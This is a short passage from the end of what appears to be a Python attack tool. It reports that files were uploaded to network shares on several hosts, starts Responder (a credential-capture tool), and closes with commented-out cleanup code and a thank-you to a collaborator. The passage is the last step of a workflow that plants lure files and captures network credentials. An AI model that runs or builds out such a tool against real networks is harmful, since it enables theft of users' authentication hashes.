    print(GREEN+f"\n[+] Deployment complete! Successfully uploaded {total_success} file(s) to {len(target_deployments)} share(s) across {len(set(h for h, s in target_deployments))} host(s)"+RESET)
    
    # Start Responder
    start_responder()
    
    # Cleanup local files (optional - comment out if you want to keep them)
    # for filename in files_to_upload:
    #     try:
    #         os.remove(filename)
    #     except:
    #         pass

#Thank you dze64 for all the help while making this, he made it much better but I wanted / needed to learn some python, had a fun making this and learning
